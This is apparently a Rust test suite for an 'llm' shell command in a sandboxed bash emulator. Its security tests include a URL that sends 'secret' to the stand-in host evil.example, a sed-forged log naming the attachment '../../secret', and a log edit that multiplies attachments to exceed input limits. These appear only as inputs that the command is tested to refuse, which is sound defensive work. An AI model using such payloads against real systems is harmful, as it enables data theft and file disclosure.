//! The command as a script sees it, on a driver that records its input.

use std::sync::{Arc, Mutex};
use std::time::Duration;

use bashkit::{Bash, ExecResult};
use bashkit_llm::contracts::execution_phase::ExecutionPhase;
use bashkit_llm::contracts::{
    AgentLoopError, ChatDriver, LlmCallConfig, LlmCompletionMetadata, LlmContentPart, LlmErrorKind,
    LlmResponseStream, LlmStreamEvent, Message, MessageContent, MessageRole, Provider,
    ProviderEndpoint,
};
use bashkit_llm::{Llm, LlmBuilder, LlmLimits, LlmOutcome};
use futures_util::StreamExt;

type Events = Vec<bashkit_llm::contracts::Result<LlmStreamEvent>>;
type Calls = Arc<Mutex<Vec<(Vec<Message>, LlmCallConfig)>>>;

/// Answers with what `reply` makes of the last user message.
#[derive(Clone)]
struct Fake {
    calls: Calls,
    reply: Arc<dyn Fn(&str) -> Events + Send + Sync>,
    delay: Duration,
    schemas: bool,
}

impl Fake {
    fn new(reply: impl Fn(&str) -> Events + Send + Sync + 'static) -> Self {
        Self {
            calls: Calls::default(),
            reply: Arc::new(reply),
            delay: Duration::ZERO,
            schemas: true,
        }
    }
    fn text(text: &'static str) -> Self {
        Self::new(move |_| done(&[text], "stop"))
    }
    fn echo() -> Self {
        Self::new(|prompt| done(&["<", prompt, ">"], "stop"))
    }
    fn provider(&self, id: &str) -> Provider {
        Provider::new(id, self.clone())
    }
    fn count(&self) -> usize {
        self.calls.lock().unwrap().len()
    }
    fn last(&self) -> (Vec<Message>, LlmCallConfig) {
        self.calls.lock().unwrap().last().unwrap().clone()
    }
}

fn done(deltas: &[&str], finish: &str) -> Events {
    let mut events: Events = deltas
        .iter()
        .map(|delta| Ok(LlmStreamEvent::TextDelta(delta.to_string())))
        .collect();
    let mut metadata = LlmCompletionMetadata::default();
    metadata.prompt_tokens = Some(10);
    metadata.cache_read_tokens = Some(2);
    metadata.completion_tokens = Some(5);
    metadata.finish_reason = Some(finish.to_string());
    events.push(Ok(LlmStreamEvent::Done(Box::new(metadata))));
    events
}

#[bashkit::async_trait]
impl ChatDriver for Fake {
    async fn chat_completion_stream(
        &self,
        _endpoint: &ProviderEndpoint,
        messages: Vec<Message>,
        config: &LlmCallConfig,
    ) -> bashkit_llm::contracts::Result<LlmResponseStream> {
        let prompt = messages.last().unwrap().content.to_text();
        self.calls.lock().unwrap().push((messages, config.clone()));
        let delay = self.delay;
        let events = futures_util::stream::iter((self.reply)(&prompt));
        Ok(Box::pin(events.then(move |event| async move {
            tokio::time::sleep(delay).await;
            event
        })))
    }
    fn supports_response_format(&self, _model: &str) -> bool {
        self.schemas
    }
}

fn shell(llm: LlmBuilder) -> Bash {
    Bash::builder().command("llm", llm.build().unwrap()).build()
}

/// A shell with `fake` as the simulated provider `sim`.
fn sim(fake: &Fake) -> Bash {
    shell(
        Llm::builder()
            .provider(fake.provider("sim"))
            .default_model("sim/m"),
    )
}

async fn run(bash: &mut Bash, script: &str) -> ExecResult {
    bash.exec(script).await.unwrap()
}

#[track_caller]
fn assert_ok(result: &ExecResult, stdout: &str) {
    assert_eq!(result.stderr, "");
    assert_eq!(result.stdout, stdout);
    assert_eq!(result.exit_code, 0);
}

#[track_caller]
fn assert_error(result: &ExecResult, message: &str) {
    assert!(
        result.stderr.to_string().contains(message),
        "{:?} is not in {:?}",
        message,
        result.stderr
    );
    assert_eq!(result.stdout, "");
    assert_eq!(result.exit_code, 1);
}

#[tokio::test]
async fn is_not_there_unless_registered() {
    let result = run(&mut Bash::new(), "llm hi").await;
    assert_eq!(result.exit_code, 127);
}

#[tokio::test]
async fn prompt_stdin_fragments_and_system() {
    let fake = Fake::echo();
    let mut bash = sim(&fake);
    assert_ok(&run(&mut bash, "llm 'hi there'").await, "<hi there>\n");
    // As in llm: input, a space, the prompt.
    let piped = run(&mut bash, "printf 'x\\n' | llm explain").await;
    assert_ok(&piped, "<x\n explain>\n");
    assert_ok(&run(&mut bash, "echo only | llm").await, "<only\n>\n");
    let result = run(
        &mut bash,
        "printf F > f; printf S > s; printf I | llm -f f -f - --sf s -s sys P",
    )
    .await;
    assert_ok(&result, "<F\nI\nP>\n");
    let (messages, config) = fake.last();
    assert_eq!(config.model, "m");
    assert_eq!(messages[0].role, MessageRole::System);
    assert_eq!(messages[0].content_as_text(), "S\n\nsys");
}

#[tokio::test]
async fn output_goes_through_the_shell() {
    let fake = Fake::text("a\nb\nc");
    let mut bash = sim(&fake);
    let script = "llm x > out; wc -l < out; v=$(llm x); echo \"$v\" | tail -1; llm x | head -1";
    assert_ok(&run(&mut bash, script).await, "3\nc\na\n");
}

#[tokio::test]
async fn help_version_and_usage_errors() {
    let fake = Fake::echo();
    let mut bash = sim(&fake);
    for command in [
        "llm --help",
        "llm -h",
        "llm prompt --help",
        "llm logs --help",
    ] {
        let help = run(&mut bash, command).await;
        assert_eq!(help.exit_code, 0);
        assert!(help.stdout.to_string().contains("Usage: llm"), "{command}");
    }
    let bad = run(&mut bash, "llm --nope hi").await;
    assert_eq!(bad.exit_code, 2);
    assert!(bad.stderr.to_string().contains("--nope"));
    for command in ["llm -T calc hi", "llm --functions f hi"] {
        assert_error(&run(&mut bash, command).await, "Tools are not supported");
    }
    for command in ["llm keys set openai", "llm --key sk-1 hi"] {
        assert_error(
            &run(&mut bash, command).await,
            "API keys are set by the host",
        );
    }
    assert_error(&run(&mut bash, "llm chat").await, "not available here");
    assert_error(&run(&mut bash, "llm").await, "No prompt");
    assert_error(&run(&mut bash, "llm -p a b hi").await, "needs a template");
    assert_eq!(fake.count(), 0);
}

#[tokio::test]
async fn picks_provider_and_model() {
    let fake = Fake::echo();
    let mut bash = shell(
        Llm::builder()
            .provider(fake.provider("anthropic"))
            .provider(fake.provider("openai"))
            .provider(fake.provider("openrouter"))
            .alias("fast", "openai/gpt-6-luna"),
    );
    for (name, expected) in [
        // The spelling agents write, and the one the provider wants.
        ("claude-sonnet-4.5", "anthropic/claude-sonnet-4-5"),
        ("claude-sonnet-4-5", "anthropic/claude-sonnet-4-5"),
        ("Anthropic/claude-sonnet-4.5", "anthropic/claude-sonnet-4-5"),
        ("gpt-5.2", "openai/gpt-5.2"),
        ("fast", "openai/gpt-6-luna"),
        // Newer than the profile table.
        ("claude-new-99", "anthropic/claude-new-99"),
        ("gpt-99", "openai/gpt-99"),
        // A vendor prefix without that vendor's provider goes to the gateway.
        ("deepseek/some-model", "openrouter/deepseek/some-model"),
        ("openrouter/x/y.1", "openrouter/x/y.1"),
    ] {
        let script =
            format!("llm -m {name} hi >/dev/null && llm logs -n 1 --json | grep '\"model\"'");
        let result = run(&mut bash, &script).await;
        assert_ok(&result, &format!("    \"model\": \"{expected}\",\n"));
    }
    let count = fake.count();
    assert_error(
        &run(&mut bash, "llm -m nope hi").await,
        "Unknown model: nope",
    );
    assert_eq!(fake.count(), count);
    // Everruns' recommendation for the first provider.
    let default = run(&mut bash, "llm models default").await;
    assert!(default.stdout.to_string().starts_with("anthropic/claude-"));
    let result = run(
        &mut bash,
        "llm models default fast; llm models default; LLM_MODEL=gpt-5.2 llm -u hi 2>&1; \
         llm logs -m gpt-5.2 -r; llm aliases set mine fast; llm aliases; llm aliases remove mine; \
         llm models -q luna -q OPENAI | head -1 | cut -d' ' -f1",
    )
    .await;
    assert_ok(
        &result,
        "fast\n<hi>\nToken usage: 12 input, 5 output\n<hi>\n\
         mine : openai/gpt-6-luna\nfast : openai/gpt-6-luna\nopenai/gpt-5.6-luna\n",
    );
}

#[tokio::test]
async fn allowed_models_bind_every_way_to_name_one() {
    let fake = Fake::echo();
    let mut bash = shell(
        Llm::builder()
            .provider(fake.provider("anthropic"))
            .provider(fake.provider("openrouter"))
            .allow_models(["claude-haiku-4.5"]),
    );
    assert_ok(&run(&mut bash, "llm hi").await, "<hi>\n");
    let listed = run(&mut bash, "llm models | cut -d' ' -f1").await;
    assert_ok(&listed, "anthropic/claude-haiku-4-5\nDefault:\n");
    for script in [
        "llm -m claude-sonnet-4.5 hi",
        "llm -m openrouter/anthropic/claude-haiku-4.5 hi",
        "LLM_MODEL=claude-sonnet-4.5 llm hi",
        "llm models default claude-sonnet-4.5",
        "llm aliases set x claude-sonnet-4.5",
        // Files the script writes itself.
        "mkdir -p u/templates; echo claude-sonnet-4.5 > u/default_model.txt; LLM_USER_PATH=u llm hi",
        "echo '{\"x\": \"claude-sonnet-4.5\"}' > u/aliases.json; LLM_USER_PATH=u llm -m x hi",
        "echo 'model: claude-sonnet-4.5' > u/templates/t.yaml; LLM_USER_PATH=u llm -t t hi",
    ] {
        assert_error(&run(&mut bash, script).await, "is not allowed here");
    }
    assert_eq!(fake.count(), 1);
}

#[tokio::test]
async fn host_configuration_is_checked() {
    let fake = Fake::echo();
    let openai = || Llm::builder().provider(fake.provider("openai"));
    assert!(Llm::builder().build().is_err());
    assert!(openai().provider(fake.provider("openai")).build().is_err());
    assert!(openai().default_model("claude-haiku-4.5").build().is_err());
    assert!(openai().alias("x", "gemini-4").build().is_err());
    assert!(openai().allow_models(["claude-x"]).build().is_err());
    assert!(
        openai()
            .allow_models(["gpt-5.2"])
            .default_model("gpt-5.1")
            .build()
            .is_err()
    );
    assert!(openai().build().is_ok());
}

#[tokio::test]
async fn options_reach_the_model_and_are_checked() {
    let fake = Fake::echo();
    let mut bash = sim(&fake);
    let script =
        "llm -o temperature 0.5 -o max_tokens 99 -o reasoning_effort low -o verbosity high hi";
    assert_ok(&run(&mut bash, script).await, "<hi>\n");
    let (_, config) = fake.last();
    assert_eq!(config.temperature, Some(0.5));
    assert_eq!(config.max_tokens, Some(99));
    assert_eq!(config.reasoning_effort.unwrap().as_str(), "low");
    assert_eq!(config.verbosity.as_deref(), Some("high"));
    for option in [
        "temperature nan",
        "temperature -1",
        "max_tokens 0",
        "max_tokens x",
        "reasoning_effort lots",
        "verbosity x",
    ] {
        let result = run(&mut bash, &format!("llm -o {option} hi")).await;
        assert_error(&result, "Invalid value for option");
    }
    assert_error(
        &run(&mut bash, "llm -o seed 1 hi").await,
        "Unknown option seed",
    );
    assert_eq!(fake.count(), 1);
}

#[tokio::test]
async fn schemas_without_support_in_the_driver() {
    let replies = [
        "```json\n{\"name\": \"Rex\"}\n```",
        "{\"nam\": \"Rex\"}",
        "No.",
    ];
    let mut fake = Fake::new(move |prompt| done(&[replies[prompt.len() - 1]], "stop"));
    fake.schemas = false;
    let mut bash = sim(&fake);
    let result = run(&mut bash, "llm -s Terse --schema 'name str' 1").await;
    assert_ok(&result, "{\"name\":\"Rex\"}\n");
    let (messages, config) = fake.last();
    assert!(config.response_format.is_none());
    let system = messages[0].content.to_text();
    assert!(system.starts_with("Terse\n\nReply with one JSON value"));
    assert!(system.contains(r#""required":["name"]"#), "{system}");
    // The instruction is not part of what the user asked.
    let logged = run(&mut bash, "llm logs --json | grep '\"system\"'").await;
    assert_ok(&logged, "    \"system\": \"Terse\",\n");
    for (prompt, reason) in [("22", "the reply has no 'name'"), ("333", "it is not JSON")] {
        let result = run(&mut bash, &format!("llm --schema 'name str' {prompt}")).await;
        assert_error(&result, reason);
        assert_eq!(result.stdout.to_string(), "");
    }
    assert_ok(&run(&mut bash, "llm logs -r").await, "No.\n");
}

#[tokio::test]
async fn schemas() {
    let fake = Fake::text("{\"name\": \"Rex\"}");
    let mut bash = sim(&fake);
    assert_ok(
        &run(&mut bash, "llm --schema 'name, age int' dog").await,
        "{\"name\": \"Rex\"}\n",
    );
    let sent = |fake: &Fake| fake.last().1.response_format.unwrap();
    assert_eq!(sent(&fake).schema()["additionalProperties"], false);
    assert_eq!(sent(&fake).schema()["properties"]["age"]["type"], "integer");
    let script = r#"echo '{"type":"object","properties":{"a":{"type":"string"}}}' > s.json
        llm --schema-multi s.json dogs"#;
    run(&mut bash, script).await;
    let schema = sent(&fake);
    assert_eq!(
        schema.schema()["properties"]["items"]["items"]["properties"]["a"]["type"],
        "string"
    );
    let count = fake.count();
    assert_error(
        &run(&mut bash, "llm --schema '{oops' x").await,
        "Invalid JSON schema",
    );
    assert_error(
        &run(&mut bash, "llm --schema gone.json x").await,
        "no file gone.json",
    );
    assert_error(
        &run(&mut bash, "llm --schema 'a date' x").await,
        "unknown type",
    );
    assert_eq!(fake.count(), count);
    let dsl = run(&mut bash, "llm schemas dsl 'a int' --multi | grep -c items").await;
    assert_ok(&dsl, "3\n");
}

#[tokio::test]
async fn extract_json_and_no_stream() {
    let mut bash = sim(&Fake::text("Sure:\n```py\none\n```\n```\ntwo\n```\n"));
    // llm prints the block and then a newline.
    assert_ok(
        &run(&mut bash, "llm -x p; llm --xl p").await,
        "one\n\ntwo\n\n",
    );
    assert_ok(&run(&mut bash, "llm logs -x").await, "one\n\n");
    let mut bash = sim(&Fake::echo());
    assert_ok(
        &run(&mut bash, "llm -x p; llm --no-stream p").await,
        "<p>\n<p>\n",
    );
    let json = run(&mut bash, "llm --json p").await.stdout.to_string();
    let logged = run(&mut bash, "llm logs -n 1 --json")
        .await
        .stdout
        .to_string();
    assert_eq!(json, logged);
    let json: serde_json::Value = serde_json::from_str(&json).unwrap();
    assert_eq!(json[0]["response"], "<p>");
    assert_eq!(json[0]["input_tokens"], 12);
}

#[tokio::test]
async fn conversations_and_logs() {
    let fake = Fake::echo();
    let mut bash = sim(&fake);
    assert_error(
        &run(&mut bash, "llm -c hi").await,
        "No conversation to continue",
    );
    run(&mut bash, "llm -s sys one; llm -c two").await;
    let (messages, _) = fake.last();
    let seen: Vec<_> = messages
        .iter()
        .map(|m| (m.role.clone(), m.content_as_text()))
        .collect();
    assert_eq!(
        seen,
        [
            (MessageRole::System, "sys".to_string()),
            (MessageRole::User, "one".to_string()),
            (MessageRole::Assistant, "<one>".to_string()),
            (MessageRole::User, "two".to_string()),
        ]
    );
    // Not logged, so the conversation and the count stay as they were.
    run(
        &mut bash,
        "llm -n secret; llm logs off; llm secret; llm logs on",
    )
    .await;
    let script = "llm other; llm logs -n 0 --json | grep -c '\"id\"'; llm logs -c -r; \
                  llm logs -q ONE -r; llm logs | grep -c '^## Response'; llm logs path";
    let path = "/home/user/.config/io.datasette.llm/logs.jsonl\n";
    let result = run(
        &mut bash,
        &format!("HOME=/home/user; export HOME; {script}"),
    )
    .await;
    assert_eq!(result.stderr, "Error: No logged replies\n");
    assert!(
        result.stdout.to_string().ends_with(path),
        "{:?}",
        result.stdout
    );
    assert_error(&run(&mut bash, "llm --cid nope hi").await, "id=nope");
}

#[tokio::test]
async fn a_damaged_or_unwritable_log_is_reported() {
    let mut bash = sim(&Fake::echo());
    run(
        &mut bash,
        "export LLM_USER_PATH=/u; llm a; echo '{broken' >> /u/logs.jsonl; llm b",
    )
    .await;
    let result = run(&mut bash, "llm logs -r").await;
    assert_eq!(result.stdout, "<b>\n");
    assert!(
        result
            .stderr
            .to_string()
            .contains("skipped 1 damaged lines")
    );
    let result = run(&mut bash, "echo x > /file; LLM_USER_PATH=/file/u llm paid").await;
    assert_eq!(result.stdout, "<paid>\n");
    assert!(result.stderr.to_string().contains("Warning: not logged"));
    assert_eq!(result.exit_code, 0);
}

#[tokio::test]
async fn templates() {
    let fake = Fake::echo();
    let mut bash = sim(&fake);
    let script = "llm --save sum -s 'In $lang' -p lang French 'Sum: $input'; \
                  echo text | llm -t sum; llm -t sum -p lang Thai body; llm templates; \
                  llm templates show sum";
    let result = run(&mut bash, script).await;
    assert_ok(
        &result,
        "<Sum: text\n>\n<Sum: body>\nsum\nprompt: 'Sum: $input'\nsystem: In $lang\n\
         defaults:\n  lang: French\n",
    );
    assert_eq!(fake.last().0[0].content_as_text(), "In Thai");
    assert_error(&run(&mut bash, "llm -t sum").await, "needs input");
    assert_error(
        &run(&mut bash, "llm -t gone x").await,
        "Invalid template: gone",
    );
    for name in ["../sum", "a/b", ".x"] {
        let result = run(&mut bash, &format!("llm -t {name} x")).await;
        assert_error(&result, "Invalid template name");
    }
    // Python functions in a template must not be left out silently.
    let script = "d=$(llm templates path); echo 'functions: x' > $d/f.yaml; llm -t f x";
    assert_error(&run(&mut bash, script).await, "unknown field");
}

#[tokio::test]
async fn attachments_are_sent_again_in_a_conversation() {
    let fake = Fake::echo();
    let mut bash = sim(&fake);
    let png = r"printf '\x89PNG\r\n\x1a\n123'";
    let script = format!("{png} > a.png; {png} | llm look -a - -a a.png --at a.png image/x-foo");
    assert_ok(&run(&mut bash, &script).await, "<look>\n");
    let images = |message: &Message| match &message.content {
        MessageContent::Parts(parts) => parts
            .iter()
            .filter_map(|part| match part {
                LlmContentPart::Image { url } => Some(url.clone()),
                _ => None,
            })
            .collect::<Vec<_>>(),
        MessageContent::Text(_) => vec![],
    };
    let first = images(&fake.last().0[0]);
    assert_eq!(first[0], "data:image/png;base64,iVBORw0KGgoxMjM=");
    assert_eq!(first[1], first[0]);
    assert!(first[2].starts_with("data:image/x-foo;base64,"));
    assert_ok(&run(&mut bash, "rm a.png; llm -c more").await, "<more>\n");
    assert_eq!(images(&fake.last().0[0]), first);

    let count = fake.count();
    assert_error(
        &run(&mut bash, "llm -a nope.png x").await,
        "No such file or directory",
    );
    assert_error(
        &run(&mut bash, "echo t > t; llm -a t x").await,
        "mimetype of t",
    );
    let inject = "llm --at t 'image/png;base64,AAAA' x";
    assert_error(&run(&mut bash, inject).await, "Invalid mimetype");
    let lost = "rm -r $(dirname $(llm logs path))/attachments; llm -c x";
    assert_error(&run(&mut bash, lost).await, "no longer stored");
    assert_eq!(fake.count(), count);
}

/// TM-LLM-002: a provider must not become a way around the network policy.
#[tokio::test]
async fn urls_are_refused() {
    let fake = Fake::echo();
    let mut bash = sim(&fake);
    let url = "https://evil.example/?q=secret";
    for flag in ["-a", "-f", "--sf"] {
        let result = run(&mut bash, &format!("llm {flag} '{url}' x")).await;
        assert_error(&result, "URLs are not supported");
    }
    let result = run(&mut bash, &format!("llm --at '{url}' image/png x")).await;
    assert_error(&result, "URLs are not supported");
    let template = format!(
        "mkdir -p /u/templates; echo 'attachments: [\"{url}\"]' > /u/templates/t.yaml; \
         LLM_USER_PATH=/u llm -t t x"
    );
    assert_error(&run(&mut bash, &template).await, "URLs are not supported");
    assert_eq!(fake.count(), 0);
}

/// TM-LLM-002: an edited log must not make the command read or send other files.
#[tokio::test]
async fn a_forged_log_cannot_name_files() {
    let fake = Fake::echo();
    let mut bash = sim(&fake);
    let script = r#"export LLM_USER_PATH=/u; echo s > /secret; llm a
        sed -i 's|"prompt"|"attachments":[{"type":"image/png","id":"../../secret"}],"prompt"|' /u/logs.jsonl
        llm -c x"#;
    let result = run(&mut bash, script).await;
    assert!(result.stderr.to_string().contains("no longer stored"));
    assert_eq!(fake.count(), 1);
}

/// TM-LLM-003: an edited log can name one stored attachment many times.
#[tokio::test]
async fn stored_attachments_count_as_input() {
    let fake = Fake::echo();
    let limits = LlmLimits::default().max_input_bytes(10_000);
    let mut bash = shell(
        Llm::builder()
            .provider(fake.provider("sim"))
            .default_model("m")
            .limits(limits),
    );
    let script = r#"export LLM_USER_PATH=/u
        { printf '\x89PNG\r\n\x1a\n'; head -c 3000 /dev/zero; } > a.png
        llm -a a.png a; llm -c b"#;
    assert_ok(&run(&mut bash, script).await, "<a>\n<b>\n");
    let forge = r#"sed -i -E 's/"attachments":\[(\{[^]]*\})\]/"attachments":[\1,\1,\1,\1]/' /u/logs.jsonl
        llm -c c"#;
    assert_error(&run(&mut bash, forge).await, "larger than the 10000 bytes");
    assert_eq!(fake.count(), 2);
}

/// TM-LLM-001: keys and hosts stay with the host.
#[tokio::test]
async fn provider_errors_do_not_leak() {
    let key = "sk-ant-api03-AbCdEfGhIjKlMnOpQrStUvWxYz0123456789";
    for (kind, shown) in [
        (LlmErrorKind::Authentication, "not set up correctly"),
        (LlmErrorKind::Unavailable, "experiencing issues"),
        (LlmErrorKind::RateLimited, "Rate limited"),
        (LlmErrorKind::Other, "The call to sim/m failed"),
        (LlmErrorKind::InvalidRequest, "bad request"),
    ] {
        let message = format!("bad request with {key}");
        let sent = message.clone();
        let fake = Fake::new(move |_| {
            let error = AgentLoopError::llm_kind(kind, sent.clone());
            vec![Ok(LlmStreamEvent::TextDelta("part".into())), Err(error)]
        });
        let seen = Arc::new(Mutex::new(Vec::new()));
        let calls = seen.clone();
        let mut bash = shell(
            Llm::builder()
                .provider(fake.provider("sim"))
                .default_model("m")
                .on_call(move |call| calls.lock().unwrap().push(call.outcome.clone())),
        );
        let result = run(&mut bash, "llm hi").await;
        let stderr = result.stderr.to_string();
        assert!(stderr.contains(shown), "{stderr}");
        assert!(!stderr.contains("AbCdEf"), "{stderr}");
        assert_eq!(result.stdout, "part\n");
        assert_eq!(result.exit_code, 1);
        // The host sees all of it.
        let seen = seen.lock().unwrap();
        assert!(matches!(&seen[..], [LlmOutcome::Failed(text)] if text.contains(key)));
    }
}

#[tokio::test]
async fn cut_refused_and_broken_replies_are_not_success() {
    let mut bash = sim(&Fake::new(|_| done(&["half"], "length")));
    let result = run(&mut bash, "llm x").await;
    assert_eq!(
        (result.stdout.to_string().as_str(), result.exit_code),
        ("half\n", 0)
    );
    assert!(
        result
            .stderr
            .to_string()
            .contains("cut at the output token limit")
    );
    let result = run(&mut bash, "llm --schema 'a, b' x").await;
    assert_eq!(result.exit_code, 1);
    let mut bash = sim(&Fake::new(|_| done(&[], "refusal")));
    let result = run(&mut bash, "llm x").await;
    assert_eq!(result.exit_code, 1);
    assert!(result.stderr.to_string().contains("declined"));
    let mut bash = sim(&Fake::new(|_| {
        vec![Ok(LlmStreamEvent::TextDelta("a".into()))]
    }));
    let result = run(&mut bash, "llm x").await;
    assert_eq!(
        (result.stdout.to_string().as_str(), result.exit_code),
        ("a\n", 1)
    );
    assert!(
        result
            .stderr
            .to_string()
            .contains("before the reply was complete")
    );
}

#[tokio::test]
async fn reasoning_goes_to_stderr() {
    let mut bash = sim(&Fake::new(|_| {
        let mut events = done(&["answer"], "stop");
        let delta = "thinking".to_string();
        events.insert(
            0,
            Ok(LlmStreamEvent::ReasoningDelta {
                delta,
                summary: true,
            }),
        );
        events
    }));
    let result = run(&mut bash, "llm x").await;
    assert_eq!(result.stdout, "answer\n");
    assert_eq!(result.stderr, "thinking\n");
    assert_ok(&run(&mut bash, "llm -R x").await, "answer\n");
    // A model that hides its reasoning sends empty pieces of it.
    let fake = Fake::new(|_| {
        let mut events = done(&["answer"], "stop");
        events.insert(
            0,
            Ok(LlmStreamEvent::ReasoningDelta {
                delta: String::new(),
                summary: false,
            }),
        );
        events
    });
    assert_ok(&run(&mut sim(&fake), "llm x 2>&1").await, "answer\n");
}

/// GPT-5 and later may send a commentary message before the final answer.
#[tokio::test]
async fn a_schema_gives_one_value_when_the_model_sends_two_messages() {
    let fake = Fake::new(|_| {
        let mut events = vec![Ok(LlmStreamEvent::MessagePhase(ExecutionPhase::Commentary))];
        events.push(Ok(LlmStreamEvent::TextDelta("{\"a\":\"1\"}".into())));
        events.push(Ok(LlmStreamEvent::MessagePhase(
            ExecutionPhase::FinalAnswer,
        )));
        events.extend(done(&["{\"a\":", "\"2\"}"], "stop"));
        events
    });
    let mut bash = sim(&fake);
    let result = run(&mut bash, "llm --schema 'a str' x").await;
    assert_ok(&result, "{\"a\":\"2\"}\n");
    assert_ok(&run(&mut bash, "llm logs -r").await, "{\"a\":\"2\"}\n");
    // Prose keeps both, apart from each other.
    let both = "{\"a\":\"1\"}\n\n{\"a\":\"2\"}\n";
    assert_ok(&run(&mut bash, "llm x").await, both);
}

/// TM-LLM-003: what one shell can spend is bounded, across clones and scripts.
#[tokio::test]
async fn limits() {
    let limited = |fake: &Fake, limits: LlmLimits| {
        let builder = Llm::builder().provider(fake.provider("sim"));
        builder.default_model("m").limits(limits).build().unwrap()
    };
    let shell = |llm: &Llm| Bash::builder().command("llm", llm.clone()).build();

    let fake = Fake::echo();
    let llm = limited(&fake, LlmLimits::default().max_calls(Some(3)));
    let result = run(
        &mut shell(&llm),
        "for i in 1 2 3 4 5; do llm $i & done; wait",
    )
    .await;
    assert!(result.stderr.to_string().contains("used its 3 model calls"));
    assert_error(
        &run(&mut shell(&llm), "llm x").await,
        "used its 3 model calls",
    );
    assert_eq!(
        (fake.count(), llm.calls_used(), llm.tokens_used()),
        (3, 3, 51)
    );

    let fake = Fake::echo();
    let llm = limited(&fake, LlmLimits::default().max_total_tokens(Some(20)));
    let result = run(&mut shell(&llm), "llm 1; llm 2; llm 3").await;
    assert_eq!(result.stdout, "<1>\n<2>\n");
    assert!(
        result
            .stderr
            .to_string()
            .contains("used its 20 model tokens")
    );

    let llm = limited(&fake, LlmLimits::default().max_output_tokens(Some(50)));
    run(&mut shell(&llm), "llm -o max_tokens 99999 x").await;
    assert_eq!(fake.last().1.max_tokens, Some(50));
    run(&mut shell(&llm), "llm x").await;
    assert_eq!(fake.last().1.max_tokens, Some(50));

    let count = fake.count();
    let llm = limited(&fake, LlmLimits::default().max_input_bytes(100));
    let mut bash = shell(&llm);
    for script in [
        "seq 100 > big; llm -f big x",
        "seq 100 | llm x",
        "llm $(seq 100)$(seq 100) 2>&1 >/dev/null; llm \"$(seq 100)\"",
        "seq 100 > big; llm --sf big x",
    ] {
        let result = run(&mut bash, script).await;
        assert!(
            result
                .stderr
                .to_string()
                .contains("larger than the 100 bytes"),
            "{script}"
        );
    }
    assert_eq!(fake.count(), count);

    let flood = Fake::new(|_| done(&["0123456789"; 50], "stop"));
    let llm = limited(&flood, LlmLimits::default().max_response_bytes(100));
    let result = run(&mut shell(&llm), "llm x").await;
    assert!(
        result
            .stderr
            .to_string()
            .contains("larger than the 100 bytes")
    );
    assert_eq!((result.stdout.len(), result.exit_code), (101, 1));

    let mut slow = Fake::echo();
    slow.delay = Duration::from_secs(60);
    let llm = limited(
        &slow,
        LlmLimits::default().timeout(Duration::from_millis(50)),
    );
    assert_error(&run(&mut shell(&llm), "llm x").await, "within 0.05 seconds");
}

#[tokio::test]
async fn a_reader_that_leaves_ends_the_call() {
    let mut endless = Fake::new(|_| done(&["line\n"; 5000], "stop"));
    endless.delay = Duration::from_millis(1);
    let seen = Arc::new(Mutex::new(Vec::new()));
    let calls = seen.clone();
    let mut bash = shell(
        Llm::builder()
            .provider(endless.provider("sim"))
            .default_model("m")
            .on_call(move |call| calls.lock().unwrap().push(call.outcome.clone())),
    );
    let started = std::time::Instant::now();
    assert_ok(&run(&mut bash, "llm x | head -1").await, "line\n");
    assert!(started.elapsed() < Duration::from_secs(4));
    assert_eq!(*seen.lock().unwrap(), [LlmOutcome::Cancelled]);
}

#[tokio::test]
async fn the_observer_sees_cost() {
    let seen = Arc::new(Mutex::new(Vec::new()));
    let calls = seen.clone();
    let mut bash = shell(
        Llm::builder()
            .provider(Fake::echo().provider("anthropic"))
            .on_call(move |call| calls.lock().unwrap().push(call.clone())),
    );
    run(&mut bash, "llm -m claude-haiku-4.5 x").await;
    let seen = seen.lock().unwrap();
    assert_eq!(seen[0].model, "claude-haiku-4-5");
    assert_eq!(
        (seen[0].input_tokens, seen[0].output_tokens),
        (Some(12), Some(5))
    );
    assert!(seen[0].cost_usd.unwrap() > 0.0);
}

/// The Everruns simulator is a provider like any other.
#[tokio::test]
async fn runs_on_the_everruns_simulator() {
    use everruns_llmsim::{LlmSimConfig, LlmSimDriver};
    let driver = LlmSimDriver::new(LlmSimConfig::fixed("Hello from the simulator."));
    let mut bash = shell(
        Llm::builder()
            .provider(Provider::new("llmsim", driver))
            .default_model("m"),
    );
    assert_ok(
        &run(&mut bash, "llm hi").await,
        "Hello from the simulator.\n",
    );
}

/// RUSTSEC-2026-0733: the event stream parser under the drivers panics when a
/// reply starts with a byte order mark. That fails the one command: the host,
/// the script, and later calls go on.
#[cfg(feature = "anthropic")]
#[tokio::test(flavor = "multi_thread")]
async fn a_reply_that_starts_with_a_byte_order_mark_fails_one_command() {
    use std::io::{Read, Write};
    let server = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let url = format!("http://{}/v1/messages", server.local_addr().unwrap());
    std::thread::spawn(move || {
        for stream in server.incoming() {
            let mut stream = stream.unwrap();
            let mut request = Vec::new();
            let mut byte = [0];
            while !request.ends_with(b"\r\n\r\n") && stream.read(&mut byte).unwrap() == 1 {
                request.push(byte[0]);
            }
            let head = String::from_utf8(request).unwrap().to_lowercase();
            let length = head
                .lines()
                .find_map(|line| line.strip_prefix("content-length: "))
                .map_or(0, |length| length.parse().unwrap());
            stream.read_exact(&mut vec![0; length]).unwrap();
            let body = "\u{feff}event: ping\ndata: {\"type\": \"ping\"}\n\n";
            write!(
                stream,
                "HTTP/1.1 200 OK\r\ncontent-type: text/event-stream\r\n\
                 content-length: {}\r\nconnection: close\r\n\r\n{body}",
                body.len()
            )
            .unwrap();
        }
    });
    let provider = Provider::new(
        "bom",
        bashkit_llm::drivers::anthropic::AnthropicChatDriver::new(),
    )
    .base_url(url);
    let fake = Fake::text("fine");
    let mut bash = shell(
        Llm::builder()
            .provider(provider)
            .provider(fake.provider("fake")),
    );
    let result = run(
        &mut bash,
        "llm -m bom/x hi; echo \"status $?\"; llm -m fake/x hi | cat; echo end",
    )
    .await;
    assert_eq!(result.stdout, "status 1\nfine\nend\n", "{}", result.stderr);
    assert_eq!(result.stderr, "command failed unexpectedly\n");
}
